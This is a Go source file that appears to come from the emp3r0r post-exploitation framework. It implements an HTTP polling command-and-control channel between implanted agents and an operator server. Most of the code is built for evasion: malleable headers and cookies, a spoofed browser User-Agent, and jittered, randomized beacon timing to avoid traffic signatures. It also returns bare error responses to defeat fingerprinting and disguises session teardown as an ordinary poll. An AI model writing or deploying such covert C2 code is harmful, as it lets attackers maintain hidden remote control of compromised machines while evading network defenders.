package transport

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net/http"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/google/uuid"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// ErrPollingRequest is used internally to tell the server mux not to treat a request as a new stream.
var ErrPollingRequest = errors.New("is generic polling request")

// HTTPChannelWrapper implements the plain HTTP stateless C2 transport.
type HTTPChannelWrapper struct {
	Config       *def.MalleableHTTPConfig
	PollInterval int
	Jitter       int
}

// HTTPClientStream proxy reads to GETs and writes to POSTs.
type HTTPClientStream struct {
	client       *http.Client
	url          string
	sessionID    string
	config       *def.MalleableHTTPConfig
	pollInterval int
	jitter       int

	// For reading we use a buffer filled by the polling loop
	readBuf []byte
	readMu  sync.Mutex
	readCh  chan []byte

	writeInFlight int32

	ctx    context.Context
	cancel context.CancelFunc
}

func setMalleableHeader(h http.Header, name, value, sessionID string) {
	if name == "" || value == "" {
		return
	}
	val := value
	if strings.Contains(value, "%s") {
		val = fmt.Sprintf(value, sessionID)
	}

	if strings.EqualFold(name, "Cookie") {
		existing := h.Get("Cookie")
		if existing != "" {
			h.Set("Cookie", existing+"; "+val)
		} else {
			h.Set("Cookie", val)
		}
	} else {
		h.Set(name, val)
	}
}

func applyMalleableConfig(req *http.Request, config *def.MalleableHTTPConfig, sessionID string) {
	if config != nil {
		// Custom static headers
		for k, v := range config.CustomHeaders {
			req.Header.Set(k, v)
		}
		// Session ID
		setMalleableHeader(req.Header, config.SessionHeader, config.SessionValue, sessionID)
	}
	// A request with no User-Agent would be sent with Go-http-client/1.1. The
	// C agent falls back to a browser string, so do the same when a profile
	// omits the header.
	if req.Header.Get("User-Agent") == "" {
		req.Header.Set("User-Agent", defaultBrowserUserAgent())
	}
}

var (
	defaultUAOnce sync.Once
	defaultUA     string
)

// BrowserUserAgent returns the process-wide browser User-Agent used whenever a
// C2 or preflight profile does not provide one.
func BrowserUserAgent() string {
	return defaultBrowserUserAgent()
}

// defaultBrowserUserAgent returns one browser string per process. A UA that
// changes on every request is itself unnatural, so keep it stable for the life
// of the agent.
func defaultBrowserUserAgent() string {
	defaultUAOnce.Do(func() {
		var seed [8]byte
		if _, err := rand.Read(seed[:]); err != nil {
			binary.LittleEndian.PutUint64(seed[:], uint64(time.Now().UnixNano()))
		}
		major := 118 + int(seed[0]%8)
		build := 5000 + int(binary.LittleEndian.Uint16(seed[1:3])%5000)
		patch := 50 + int(seed[3]%150)
		platform := "X11; Linux x86_64"
		if runtime.GOOS == "windows" {
			platform = "Windows NT 10.0; Win64; x64"
		}
		defaultUA = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.%d.%d Safari/537.36", platform, major, build, patch)
	})
	return defaultUA
}

// WriteBareStatus sends a response carrying only a status code and no body.
// Protocol errors must not include descriptive text: a fixed message makes the
// endpoint trivially fingerprintable and lets a scanner probe internal state
// (known/unknown session, body limits, shutdown) from the response body.
func WriteBareStatus(w http.ResponseWriter, status int) {
	w.WriteHeader(status)
}

// Poll timing is process-wide: every C2 stream shares the agent's current
// beacon profile, and an operator can retune it without reconnecting.
var (
	pollIntervalSec atomic.Int64
	pollJitterPct   atomic.Int64
	pollTimingSet   atomic.Bool
)

// SetPollTiming updates the beacon interval and jitter for every HTTP polling
// stream. Values are bounded so a malformed command cannot pin the agent at a
// zero-delay poll loop or integer-overflow the jitter calculation.
func SetPollTiming(interval, jitter int) {
	if interval < 1 {
		interval = 1
	}
	if interval > 86400 {
		interval = 86400
	}
	if jitter < 0 {
		jitter = 0
	}
	if jitter > 100 {
		jitter = 100
	}
	pollIntervalSec.Store(int64(interval))
	pollJitterPct.Store(int64(jitter))
	pollTimingSet.Store(true)
}

// PollTiming returns the current beacon profile and whether SetPollTiming has
// been called. A stream created by a unit test without the agent uses its own
// configured fields instead.
func PollTiming() (interval, jitter int, set bool) {
	return int(pollIntervalSec.Load()), int(pollJitterPct.Load()),
		pollTimingSet.Load()
}

// http_poll timing is randomized: a fixed long-poll hold and a fixed re-poll
// delay are both usable as a transport signature.
const (
	httpPollHoldMin = 35 * time.Second
	httpPollHoldMax = 70 * time.Second
	httpBlinkMin    = 50 * time.Millisecond
	httpBlinkMax    = 300 * time.Millisecond
)

func randomPollHold() time.Duration {
	minMs := int(httpPollHoldMin / time.Millisecond)
	maxMs := int(httpPollHoldMax / time.Millisecond)
	return time.Duration(util.RandInt(minMs, maxMs)) * time.Millisecond
}

func randomBlink() time.Duration {
	minMs := int(httpBlinkMin / time.Millisecond)
	maxMs := int(httpBlinkMax / time.Millisecond)
	return time.Duration(util.RandInt(minMs, maxMs)) * time.Millisecond
}

func (h HTTPChannelWrapper) Dial(ctx context.Context, client *http.Client, url string) (io.ReadWriteCloser, *http.Response, error) {
	if client == nil {
		return nil, nil, errors.New("HTTPChannelWrapper: http client is not initialized")
	}
	sessionID := uuid.NewString()

	stream := &HTTPClientStream{
		client:       client,
		url:          url,
		sessionID:    sessionID,
		readCh:       make(chan []byte, 100),
		config:       h.Config,
		pollInterval: h.PollInterval,
		jitter:       h.Jitter,
	}
	stream.ctx, stream.cancel = context.WithCancel(ctx)

	// Build URL with Malleable path
	u := url
	if h.Config != nil && h.Config.C2Path != "" {
		if !strings.HasSuffix(u, "/") && !strings.HasPrefix(h.Config.C2Path, "/") {
			u += "/"
		}
		u += h.Config.C2Path
	}

	// Send initialization POST to server to establish virtual stream
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, nil)
	if err != nil {
		stream.cancel()
		return nil, nil, err
	}
	applyMalleableConfig(req, h.Config, sessionID)
	if h.Config != nil {
		setMalleableHeader(req.Header, h.Config.InitHeader, h.Config.InitValue, sessionID)
	}

	resp, err := client.Do(req)
	if err != nil {
		stream.cancel()
		return nil, nil, err
	}
	if resp.StatusCode != http.StatusOK {
		stream.cancel()
		return nil, nil, fmt.Errorf("bad status on init: %d", resp.StatusCode)
	}
	// no body needed, discard
	_ = resp.Body.Close()

	// Start GET polling loop
	go stream.pollRead()

	return stream, resp, nil
}

func (h HTTPChannelWrapper) Accept(w http.ResponseWriter, req *http.Request) (io.ReadWriteCloser, error) {
	// Accept is bypassed by CC's dedicated HTTP server for `http_poll`.
	return nil, errors.New("Accept is not implemented for HTTPChannelWrapper; please use HandleHTTPSession on the server")
}

func (s *HTTPClientStream) pollRead() {
	defer s.cancel()
	u := s.url
	if s.config != nil && s.config.C2Path != "" {
		if !strings.HasSuffix(u, "/") && !strings.HasPrefix(s.config.C2Path, "/") {
			u += "/"
		}
		u += s.config.C2Path
	}
	for s.ctx.Err() == nil {
		gotData := false
		req, err := http.NewRequestWithContext(s.ctx, http.MethodGet, u, nil)
		if err != nil {
			time.Sleep(1 * time.Second)
			continue
		}
		applyMalleableConfig(req, s.config, s.sessionID)
		resp, err := s.client.Do(req)
		if err != nil {
			time.Sleep(1 * time.Second)
			continue
		}
		switch resp.StatusCode {
		case http.StatusOK:
			// Read in chunks to handle large bodies and prevent memory issues
			// This also ensures we don't discard data if the transfer is large
			buf := make([]byte, 1024*1024) // 1MB chunks
			for {
				n, rErr := resp.Body.Read(buf)
				if n > 0 {
					chunk := make([]byte, n)
					copy(chunk, buf[:n])
					select {
					case s.readCh <- chunk:
						gotData = true
					case <-s.ctx.Done():
						resp.Body.Close()
						return
					}
				}
				if rErr != nil {
					if rErr != io.EOF {
						logging.Errorf("HTTPClientStream: pollRead body read error: %v", rErr)
					}
					break
				}
			}
			resp.Body.Close()
		case http.StatusNotFound:
			resp.Body.Close()
			if atomic.LoadInt32(&s.writeInFlight) > 0 {
				continue
			}
			return
		default:
			resp.Body.Close()
		}

		// Calculate sleep interval (CS-style: interval - rand(interval * jitter / 100))
		// Range: [interval*(1-jitter/100), interval]
		interval := 10 // Safe default (seconds)
		jitter := 20   // Default jitter
		if configured, configuredJitter, set := PollTiming(); set {
			interval = configured
			jitter = configuredJitter
		} else {
			if s.pollInterval > 0 {
				interval = s.pollInterval
			}
			if s.jitter > 0 {
				jitter = s.jitter
			}
		}

		// Baseline sleep
		sleepMs := interval * 1000
		if jitter > 0 {
			maxJitterMs := (sleepMs * jitter) / 100
			if maxJitterMs > 0 {
				sleepMs -= util.RandInt(0, maxJitterMs)
			}
		}

		// If we just got data, don't sleep for the full interval. Instead,
		// perform a short, randomized "blink" to pull the rest of the stream.
		if gotData {
			select {
			case <-time.After(randomBlink()):
				continue
			case <-s.ctx.Done():
				return
			}
		}

		select {
		case <-time.After(time.Duration(sleepMs) * time.Millisecond):
		case <-s.ctx.Done():
			return
		}
	}
}

func (s *HTTPClientStream) Read(p []byte) (n int, err error) {
	s.readMu.Lock()
	defer s.readMu.Unlock()

	// If we have existing buffered data, consume it
	if len(s.readBuf) > 0 {
		n = copy(p, s.readBuf)
		s.readBuf = s.readBuf[n:]
		return n, nil
	}

	// Prefer data that was already received over a canceled context: closing
	// the stream must not drop the last poll responses before the reader sees
	// them.
	select {
	case data, ok := <-s.readCh:
		if !ok {
			return 0, io.EOF
		}
		n = copy(p, data)
		if n < len(data) {
			s.readBuf = append(s.readBuf, data[n:]...)
		}
		return n, nil
	default:
	}

	select {
	case <-s.ctx.Done():
		select {
		case data, ok := <-s.readCh:
			if !ok {
				return 0, io.EOF
			}
			n = copy(p, data)
			if n < len(data) {
				s.readBuf = append(s.readBuf, data[n:]...)
			}
			return n, nil
		default:
			return 0, io.EOF
		}
	case data, ok := <-s.readCh:
		if !ok {
			return 0, io.EOF
		}
		n = copy(p, data)
		if n < len(data) {
			s.readBuf = append(s.readBuf, data[n:]...)
		}
		return n, nil
	}
}

func (s *HTTPClientStream) Write(p []byte) (n int, err error) {
	if s.ctx.Err() != nil {
		return 0, s.ctx.Err()
	}
	atomic.AddInt32(&s.writeInFlight, 1)
	defer atomic.AddInt32(&s.writeInFlight, -1)

	u := s.url
	if s.config != nil && s.config.C2Path != "" {
		if !strings.HasSuffix(u, "/") && !strings.HasPrefix(s.config.C2Path, "/") {
			u += "/"
		}
		u += s.config.C2Path
	}

	req, err := http.NewRequestWithContext(s.ctx, http.MethodPost, u, bytes.NewBuffer(p))
	if err != nil {
		return 0, fmt.Errorf("new request: %v", err)
	}
	applyMalleableConfig(req, s.config, s.sessionID)

	resp, err := s.client.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return 0, err
	}

	if resp.StatusCode != http.StatusOK {
		return 0, fmt.Errorf("write rejected by server: %d", resp.StatusCode)
	}

	if len(body) > 0 {
		select {
		case s.readCh <- body:
		case <-s.ctx.Done():
			return 0, s.ctx.Err()
		}
	}

	return len(p), nil
}

func (s *HTTPClientStream) Close() error {
	s.cancel()

	u := s.url
	if s.config != nil && s.config.C2Path != "" {
		if !strings.HasSuffix(u, "/") && !strings.HasPrefix(s.config.C2Path, "/") {
			u += "/"
		}
		u += s.config.C2Path
	}

	// Notify server to teardown the virtual session. The close is carried in the
	// configured header/cookie, not a distinctive HTTP method, so the request
	// looks like an ordinary poll/write.
	req, _ := http.NewRequest(http.MethodPost, u, nil)
	applyMalleableConfig(req, s.config, s.sessionID)
	if s.config != nil {
		setMalleableHeader(req.Header, s.config.CloseHeader, s.config.CloseValue, s.sessionID)
	}
	// Fire and forget
	go func() {
		if resp, err := s.client.Do(req); err == nil {
			resp.Body.Close()
		}
	}()
	return nil
}

// ----------------------------------------------------
// Server Side Helpers
// ----------------------------------------------------

var serverSessions sync.Map

// HTTPServerStream is the virtual stream returned to CC
// maxPollResponseBytes bounds one http_poll response body. The C agent reads a
// response into a 64 KiB buffer, so a body that coalesced more than this is
// truncated on the agent side and corrupts the stream. It also sets the poll
// rate of a streamed download: one request per maxPollResponseBytes.
const maxPollResponseBytes = 48 * 1024

// A closing stream keeps its queued response chunks until the agent polls them.
// The poll interval bounds how quickly an empty queue is noticed; the ceiling
// bounds how long a vanished client can keep the session in the map.
const (
	httpStreamDrainPoll = 50 * time.Millisecond
	httpStreamDrainMax  = time.Minute
)

type HTTPServerStream struct {
	sessionID    string
	readBuf      []byte
	readCh       chan []byte
	writeCh      chan []byte
	ctx          context.Context
	cancel       context.CancelFunc
	readMu       sync.Mutex
	writeMu      sync.Mutex
	lastActivity time.Time
	activityMu   sync.Mutex
	closing      int32
	// authState records the verified C2 handshake. The session id is chosen by
	// the client, so only an authenticated session may bypass the HTTP
	// connection rate limiter.
	authState
}

func newHTTPServerStream(sessionID string) *HTTPServerStream {
	ctx, cancel := context.WithCancel(context.Background())
	s := &HTTPServerStream{
		sessionID:    sessionID,
		readCh:       make(chan []byte, 100),
		writeCh:      make(chan []byte, 100),
		ctx:          ctx,
		cancel:       cancel,
		lastActivity: time.Now(),
	}

	// Timeout zombie sessions
	go func() {
		for {
			select {
			case <-s.ctx.Done():
				return
			case <-time.After(5 * time.Second):
				// Check for session timeout
				s.activityMu.Lock()
				idle := time.Since(s.lastActivity)
				s.activityMu.Unlock()
				if idle > 10*time.Minute {
					logging.Warningf("HTTPServerStream: session %s timed out after %v", s.sessionID, idle)
					serverSessions.Delete(s.sessionID)
					s.Close()
					return
				}
			}
		}
	}()

	serverSessions.Store(sessionID, s)
	return s
}

func (s *HTTPServerStream) isClosing() bool {
	return atomic.LoadInt32(&s.closing) == 1
}

// anonymousBodyReadTimeout bounds how long an unauthenticated session may take
// to send a request body. Anonymous sessions exist before the C2 handshake and
// must not be able to pin a handler goroutine by dribbling a body; verified
// sessions keep the unbounded read so large transfers over slow links work.
var anonymousBodyReadTimeout = 10 * time.Second

// HTTPServerSessionID extracts the client-chosen http_poll session id from a
// request. It is shared by the request router and the session handler so the
// TLS frontend can distinguish an http_poll request from an h2conn stream
// before either backend sees it.
func HTTPServerSessionID(req *http.Request, config *def.MalleableHTTPConfig) string {
	if req == nil || config == nil || config.SessionHeader == "" {
		return ""
	}
	if strings.EqualFold(config.SessionHeader, "Cookie") {
		name := strings.SplitN(config.SessionValue, "=", 2)[0]
		if name == "" {
			return ""
		}
		cookie, err := req.Cookie(name)
		if err != nil {
			return ""
		}
		return cookie.Value
	}
	return req.Header.Get(config.SessionHeader)
}

func HandleHTTPServerSession(w http.ResponseWriter, req *http.Request, config *def.MalleableHTTPConfig) (stream *HTTPServerStream, err error) {
	if config == nil {
		return nil, errors.New("HandleHTTPServerSession: missing malleable config")
	}

	sessionID := HTTPServerSessionID(req, config)
	if sessionID == "" {
		return nil, ErrPollingRequest
	}

	// Check Init
	isInit := false
	if strings.EqualFold(config.InitHeader, "Cookie") {
		c2_cookie, cookieErr := req.Cookie(strings.Split(config.InitValue, "=")[0])
		if cookieErr == nil && c2_cookie.Value == strings.Split(config.InitValue, "=")[1] {
			isInit = true
		}
	} else {
		isInit = req.Header.Get(config.InitHeader) == config.InitValue
	}

	if isInit {
		logging.Debugf("HandleHTTPServerSession: init session %s", sessionID)
		stream = newHTTPServerStream(sessionID)
		w.WriteHeader(http.StatusOK)
		return stream, nil
	}

	// Check Close. The close is carried in the configured header/cookie, never
	// in a distinctive HTTP method (a DELETE here is a protocol tell).
	isClose := false
	if strings.EqualFold(config.CloseHeader, "Cookie") {
		c2_cookie, cookieErr := req.Cookie(strings.Split(config.CloseValue, "=")[0])
		if cookieErr == nil && c2_cookie.Value == strings.Split(config.CloseValue, "=")[1] {
			isClose = true
		}
	} else {
		isClose = req.Header.Get(config.CloseHeader) == config.CloseValue
	}

	if isClose {
		logging.Debugf("HandleHTTPServerSession: closing session %s", sessionID)
		if val, ok := serverSessions.Load(sessionID); ok {
			if stream, ok = val.(*HTTPServerStream); !ok || stream == nil {
				WriteBareStatus(w, http.StatusNotFound)
				return nil, ErrPollingRequest
			}
			stream.Close()
		}
		w.WriteHeader(http.StatusOK)
		return nil, ErrPollingRequest
	}

	// It's a polling request
	val, ok := serverSessions.Load(sessionID)
	if !ok {
		WriteBareStatus(w, http.StatusNotFound)
		return nil, ErrPollingRequest
	}
	stream, ok = val.(*HTTPServerStream)
	if !ok || stream == nil {
		WriteBareStatus(w, http.StatusNotFound)
		return nil, ErrPollingRequest
	}
	if stream.isClosing() && req.Method != http.MethodGet {
		WriteBareStatus(w, http.StatusNotFound)
		return nil, ErrPollingRequest
	}

	stream.activityMu.Lock()
	stream.lastActivity = time.Now()
	stream.activityMu.Unlock()

	switch req.Method {
	case http.MethodGet:
		if stream.isClosing() && len(stream.writeCh) == 0 {
			serverSessions.Delete(stream.sessionID)
			WriteBareStatus(w, http.StatusNotFound)
			return nil, ErrPollingRequest
		}
		// Client is reading from us. The hold is randomized so the polling
		// cadence is not a fixed signature.
		pollTimeout := randomPollHold()
		if stream.isClosing() {
			pollTimeout = 500 * time.Millisecond
		}
		select {
		case <-req.Context().Done():
		case data := <-stream.writeCh:
			w.WriteHeader(http.StatusOK)
			if _, err := w.Write(data); err != nil {
				return nil, ErrPollingRequest
			}
			// One queued write per response. HTTPServerStream.Write already
			// splits writes to maxPollResponseBytes, so the body always fits the
			// C agent's fixed read buffer; merging further chunks would push it
			// over that buffer and truncate the stream.
			return nil, ErrPollingRequest
		case <-time.After(pollTimeout):
			if stream.isClosing() {
				serverSessions.Delete(stream.sessionID)
				WriteBareStatus(w, http.StatusNotFound)
				return nil, ErrPollingRequest
			}
			// Timeout, return empty 200 OK so client polls again
			w.WriteHeader(http.StatusOK)
			return nil, ErrPollingRequest
		}
	case http.MethodPost:
		// Client is writing to us
		// A pre-auth session must not hold the handler open by dribbling a
		// body; verified sessions keep the unbounded read so large transfers
		// over slow links still work.
		if !stream.IsAuthenticated() {
			_ = http.NewResponseController(w).SetReadDeadline(time.Now().Add(anonymousBodyReadTimeout))
		}
		limitReader := http.MaxBytesReader(w, req.Body, 50*1024*1024)
		data, err := io.ReadAll(limitReader)
		if err != nil {
			logging.Warningf("HandleHTTPServerSession POST: read body: %v", err)
			WriteBareStatus(w, http.StatusRequestEntityTooLarge)
			return nil, ErrPollingRequest
		}
		if len(data) > 0 {
			select {
			case stream.readCh <- data:
				w.WriteHeader(http.StatusOK)
			case <-time.After(5 * time.Second):
				WriteBareStatus(w, http.StatusServiceUnavailable)
			}
		} else {
			w.WriteHeader(http.StatusOK)
		}
		return nil, ErrPollingRequest
	}

	return nil, ErrPollingRequest
}

func (s *HTTPServerStream) Read(p []byte) (n int, err error) {
	s.readMu.Lock()
	defer s.readMu.Unlock()

	if len(s.readBuf) > 0 {
		n = copy(p, s.readBuf)
		s.readBuf = s.readBuf[n:]
		return n, nil
	}

	select {
	case data, ok := <-s.readCh:
		if !ok {
			return 0, io.EOF
		}
		n = copy(p, data)
		if n < len(data) {
			s.readBuf = append(s.readBuf, data[n:]...)
		}
		return n, nil
	case <-s.ctx.Done():
		// Check if there is anything left in readCh before giving up
		select {
		case data, ok := <-s.readCh:
			if !ok {
				return 0, io.EOF
			}
			n = copy(p, data)
			if n < len(data) {
				s.readBuf = append(s.readBuf, data[n:]...)
			}
			return n, nil
		default:
			return 0, io.EOF
		}
	}
}

func (s *HTTPServerStream) Write(p []byte) (n int, err error) {
	if s.ctx.Err() != nil {
		return 0, s.ctx.Err()
	}

	// Split into poll-sized pieces: the C agent reads each poll response into a
	// fixed 64 KiB buffer, so one write larger than that would be truncated on
	// the agent side.
	for off := 0; off < len(p); off += maxPollResponseBytes {
		end := min(off+maxPollResponseBytes, len(p))
		buf := make([]byte, end-off)
		copy(buf, p[off:end])
		select {
		case <-s.ctx.Done():
			return off, s.ctx.Err()
		case s.writeCh <- buf:
		case <-time.After(30 * time.Second): // Backpressure so we don't block forever
			return off, fmt.Errorf("write timeout: client not pulling")
		}
	}
	return len(p), nil
}

func (s *HTTPServerStream) Close() error {
	if !atomic.CompareAndSwapInt32(&s.closing, 0, 1) {
		return nil
	}
	s.cancel()
	go func(sessionID string) {
		defer func() {
			if r := recover(); r != nil {
				logging.Errorf("HTTPServerStream: deferred cleanup panic for %s: %v", sessionID, r)
			}
		}()
		// A long download queues response chunks faster than the agent can poll
		// them. Deleting the session on a fixed timer truncated the transfer at
		// whatever the agent had pulled by then. Keep the session until the
		// queue drains, with a ceiling so a vanished client cannot pin it.
		deadline := time.Now().Add(httpStreamDrainMax)
		for len(s.writeCh) > 0 && time.Now().Before(deadline) {
			time.Sleep(httpStreamDrainPoll)
		}
		serverSessions.Delete(sessionID)
	}(s.sessionID)
	return nil
}

func IsActiveHTTPServerSession(req *http.Request, config *def.MalleableHTTPConfig) bool {
	if config == nil {
		return false
	}
	sessionID := HTTPServerSessionID(req, config)
	if sessionID == "" {
		return false
	}
	val, exists := serverSessions.Load(sessionID)
	if !exists {
		return false
	}
	// The session id is client-chosen and registered before the C2 handshake,
	// so an unauthenticated caller could otherwise mint a session and flood
	// requests that skip the rate limiters. Only exempt verified sessions.
	s, ok := val.(Authenticatable)
	return ok && s != nil && s.IsAuthenticated()
}

func init() {
	RegisterC2Channel("http_poll", "HTTP/1.1 stateless polling wrapper. Use `https://` to enable TLS", &HTTPChannelWrapper{})
}
